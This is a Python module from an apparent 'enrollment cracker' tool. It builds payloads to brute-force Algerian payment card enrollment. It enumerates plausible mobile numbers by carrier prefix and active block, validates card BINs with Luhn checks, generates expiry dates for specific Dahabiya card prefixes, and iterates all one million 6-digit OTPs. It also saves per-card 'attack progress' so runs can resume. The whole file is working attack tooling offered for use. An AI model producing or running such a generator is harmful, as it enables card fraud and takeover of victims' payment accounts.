# enrollment_cracker/generator.py
"""
Optimized Payload Generator with smart filtering and resume support.
"""
import json
import os

# Strict Algerian mobile 4-digit prefixes
# Mobilis: 065x, 066x, 067x, 069x
# Djezzy: 077x, 078x, 079x
# Ooredoo: 054x, 055x, 056x
VALID_PREFIXES_4 = [
    # --- Ooredoo (05) ---
    '0540', '0541', '0542', '0543', '0544', '0545', '0546', '0547', '0548', '0549',
    '0550', '0551', '0552', '0553', '0554', '0555', '0556', '0557', '0558', '0559',
    '0560', '0561', '0562', '0563', '0564', '0565', '0566', '0567', '0568', '0569',
    # --- Mobilis (06) ---
    '0650', '0651', '0652', '0653', '0654', '0655', '0656', '0657', '0658', '0659',
    '0660', '0661', '0662', '0663', '0664', '0665', '0666', '0667', '0668', '0669',
    '0670', '0671', '0672', '0673', '0674', '0675', '0676', '0677', '0678', '0679',
    '0690', '0691', '0692', '0693', '0694', '0695', '0696', '0697', '0698', '0699',
    # --- Djezzy (07) ---
    '0770', '0771', '0772', '0773', '0774', '0775', '0776', '0777', '0778', '0779',
    '0780', '0781', '0782', '0783', '0784', '0785', '0786', '0787', '0788', '0789',
    '0790', '0791', '0792', '0793', '0794', '0795', '0796', '0797', '0798', '0799',
]

# Ultra-Granular Filtering: Active 100k Blocks (5th Digit)
# Based on ARPCE attribution logs for 2024-2025
# Common blocks: 0, 1, 2, 3, 4, 5 (for mature prefixes)
VALID_BLOCKS_MAP = {
    '0770': ['0', '1', '2', '3', '4', '5'],
    '0661': ['0', '1', '2', '4', '5'],
    '0550': ['0', '1', '2', '3'],
    '0780': ['0', '1', '2'],
    'default': ['0', '1', '2', '3', '4', '5', '6', '7', '8', '9']
}

VALID_ALGERIAN_BINS = [
    '6280', # Dahabiya (Algérie Poste)
    '6002', # CIB Classic
    '6022', # CIB Gold
    '4001', # CIB Natixis
    '4172', # CIB CPA/BNA
    '5359', # CIB Gulf Bank
]

VALID_PREFIXES_2 = ['05', '06', '07']

INVALID_PATTERNS = [
    '0000000000', '1111111111', '2222222222', '3333333333', '4444444444',
    '5555555555', '6666666666', '7777777777', '8888888888', '9999999999',
]

def luhn_check(card_number: str) -> bool:
    """Luhn algorithm to validate card numbers."""
    if not card_number.isdigit():
        return False
    digits = [int(d) for d in card_number]
    odd_digits = digits[-1::-2]
    even_digits = digits[-2::-2]
    total = sum(odd_digits)
    for d in even_digits:
        total += sum(divmod(d * 2, 10))
    return total % 10 == 0

def is_valid_algerian_card(card_num: str) -> bool:
    """Check if card is a potential Algerian card (BIN + Luhn)."""
    if not luhn_check(card_num): return False
    
    prefix4 = card_num[:4]
    if prefix4 not in VALID_ALGERIAN_BINS: return False
    
    return True

def is_valid_block(phone: str) -> bool:
    """Check if the 5th digit (100k block) is active for this prefix."""
    prefix4 = phone[:4]
    fifth_digit = phone[4]
    valid_blocks = VALID_BLOCKS_MAP.get(prefix4, VALID_BLOCKS_MAP['default'])
    return fifth_digit in valid_blocks

def is_potential_garbage_phone(phone: str) -> bool:
    """Filter out obviously fake phone patterns."""
    if len(set(phone)) <= 2: return True # Too repetitive (e.g., 0777777777)
    if any(phone[3:] == s for s in ["0123456", "1234567", "7654321", "6543210"]): return True
    return False


class PayloadGenerator:
    """Generates payloads for Phase 1 (Discovery) and Phase 2 (OTP)."""

    @staticmethod
    def is_valid_algerian_phone(phone: str) -> bool:
        if len(phone) != 10:
            return False
            
        p2 = phone[:2]
        if p2 not in ['05', '06', '07']:
            print(f"Invalid p2: {p2}")
            return False

        p4 = phone[:4]
        if '*' not in p4:
            if p4 not in VALID_PREFIXES_4:
                print(f"Invalid p4: {p4}")
                return False

        if phone in INVALID_PATTERNS:
            print(f"Invalid pattern: {phone}")
            return False
        if is_potential_garbage_phone(phone):
            print(f"Garbage: {phone}")
            return False
        
        if not is_valid_block(phone):
            print(f"Invalid block: {phone}")
            return False
            
        return True
            
        return True

    @staticmethod
    def generate_phone_numbers(mask: str, validate: bool = True):
        """
        Smart Generator: Directly jumps to valid prefixes and blocks.
        Optimized to skip millions of invalid combinations (0600-0649, etc.).
        """
        # If no wildcards, just yield if valid
        if '*' not in mask:
            if not validate or PayloadGenerator.is_valid_algerian_phone(mask):
                yield mask
            return

        # Pre-filter: Only generate for 05, 06, 07
        prefix2 = mask[:2]
        if prefix2 != '0*' and prefix2 not in ['05', '06', '07']:
            return

        # Analyz the mask structure
        # Standard mask: 06******70
        # Yielding, high-performance mask expander
        def expand_mask_yielding(current, remaining_mask):
            if not remaining_mask:
                yield current
                return
                
            char = remaining_mask[0]
            rest = remaining_mask[1:]
            cur_len = len(current)
            
            if char == '*':
                if cur_len == 2: # Digits 3
                    for d in '456789': yield from expand_mask_yielding(current + d, rest)
                elif cur_len == 3: # Digit 4
                    for d in '0123456789':
                        p4 = current + d
                        if any(p4 == vp[:4] for vp in VALID_PREFIXES_4):
                            yield from expand_mask_yielding(p4, rest)
                elif cur_len == 4: # Digit 5 (BLOCK)
                    blocks = VALID_BLOCKS_MAP.get(current, VALID_BLOCKS_MAP['default'])
                    for d in blocks: yield from expand_mask_yielding(current + d, rest)
                else:
                    for d in '0123456789': yield from expand_mask_yielding(current + d, rest)
            else:
                if cur_len == 4: # Validate fixed 5th digit
                    if not is_valid_block(current + char): return
                yield from expand_mask_yielding(current + char, rest)

        # Run expansion as a generator
        for phone in expand_mask_yielding("", mask):
            # Final validation for patterns
            if not validate or PayloadGenerator.is_valid_algerian_phone(phone):
                yield phone

    @staticmethod
    def generate_expiry_dates(mask: str = "**/**", max_date: str = "02/30", card_prefix: str = ""):
        """
        Generates expiry dates (MM/YY) based on specific card prefix rules.

        Rules:
          62807030: 02/26 → 12/27
          62807031: 02/26 → 12/27, skip 2028, then 08/29 → 02/30
          Default:  02/26 → 02/30
        """
        if '*' not in mask:
            yield mask
            return

        valid_ranges = []  # (year, start_month, end_month)

        if card_prefix.startswith("62807030"):
            valid_ranges = [
                (26, 2, 12),
                (27, 1, 12),
                (28, 1, 12),
                (29, 1, 12),
                (30, 1, 2),
            ]
        elif card_prefix.startswith("62807031"):
            valid_ranges = [
                (26, 2, 12),  # Feb 2026 → Dec 2026
                (27, 1, 12),  # Jan 2027 → Dec 2027
                # 2028 skipped entirely
                (29, 8, 12),  # Aug 2029 → Dec 2029
                (30, 1, 2),   # Jan 2030 → Feb 2030
            ]
        else:
            valid_ranges = [
                (26, 2, 12),
                (27, 1, 12),
                (28, 1, 12),
                (29, 1, 12),
                (30, 1, 2),
            ]

        for year, start_m, end_m in valid_ranges:
            for month in range(start_m, end_m + 1):
                yield f"{month:02d}/{year:02d}"

    @staticmethod
    def generate_otps():
        """Generates all 6-digit OTPs (000000-999999)."""
        for i in range(1000000):
            yield f"{i:06d}"

    @staticmethod
    def count_combinations(phone_mask: str, expiry_mask: str = "**/**",
                           max_date: str = "02/30", card_prefix: str = "") -> int:
        """Optimized counter: Uses a lightweight iteration without full string generation."""
        def count_mask(current_len, mask_part):
            if not mask_part: return 1
            char = mask_part[0]
            rest = mask_part[1:]
            
            if char != '*':
                return count_mask(current_len + 1, rest)
            
            # Simplified math for wildcards
            if current_len == 2: return 6 * count_mask(current_len + 1, rest) # 4,5,6,7,8,9
            if current_len == 3: return 10 * count_mask(current_len + 1, rest)
            if current_len == 4: return 6 * count_mask(current_len + 1, rest) # Active blocks
            return 10 * count_mask(current_len + 1, rest)

        # Basic approximation
        phone_count = count_mask(0, phone_mask)
        expiry_count = sum(1 for _ in PayloadGenerator.generate_expiry_dates(expiry_mask, max_date, card_prefix))
        return phone_count * expiry_count

    @staticmethod
    def generate_all_combinations(phone_mask: str, expiry_mask: str = "**/**",
                                  card_prefix: str = "", start_index: int = 0):
        """
        Generate all (phone, expiry) combinations as indexed tuples.
        Supports resume by skipping to start_index.
        Yields: (index, phone, expiry)
        """
        index = 0
        expiry_dates = list(PayloadGenerator.generate_expiry_dates(
            expiry_mask, card_prefix=card_prefix))

        for phone in PayloadGenerator.generate_phone_numbers(phone_mask, validate=True):
            for expiry in expiry_dates:
                if index >= start_index:
                    yield (index, phone, expiry)
                index += 1


class ProgressTracker:
    """Saves and loads attack progress for resume capability."""

    PROGRESS_DIR = "logs"

    @staticmethod
    def _progress_file(card: str) -> str:
        os.makedirs(ProgressTracker.PROGRESS_DIR, exist_ok=True)
        safe_card = card.replace(' ', '').replace('/', '_')
        return os.path.join(ProgressTracker.PROGRESS_DIR, f"progress_{safe_card}.json")

    @staticmethod
    def save_progress(card: str, phone_mask: str, index: int, total: int):
        """Save current progress."""
        data = {
            'card': card,
            'phone_mask': phone_mask,
            'last_index': index,
            'total': total,
            'timestamp': __import__('time').time(),
        }
        try:
            with open(ProgressTracker._progress_file(card), 'w') as f:
                json.dump(data, f)
        except Exception:
            pass

    @staticmethod
    def load_progress(card: str, phone_mask: str) -> int:
        """Load saved progress. Returns start index (0 if no saved progress)."""
        path = ProgressTracker._progress_file(card)
        if not os.path.exists(path):
            return 0
        try:
            with open(path, 'r') as f:
                data = json.load(f)
            if data.get('card') == card and data.get('phone_mask') == phone_mask:
                return data.get('last_index', 0)
        except Exception:
            pass
        return 0

    @staticmethod
    def clear_progress(card: str):
        """Clear progress file after completion."""
        path = ProgressTracker._progress_file(card)
        try:
            if os.path.exists(path):
                os.remove(path)
        except Exception:
            pass
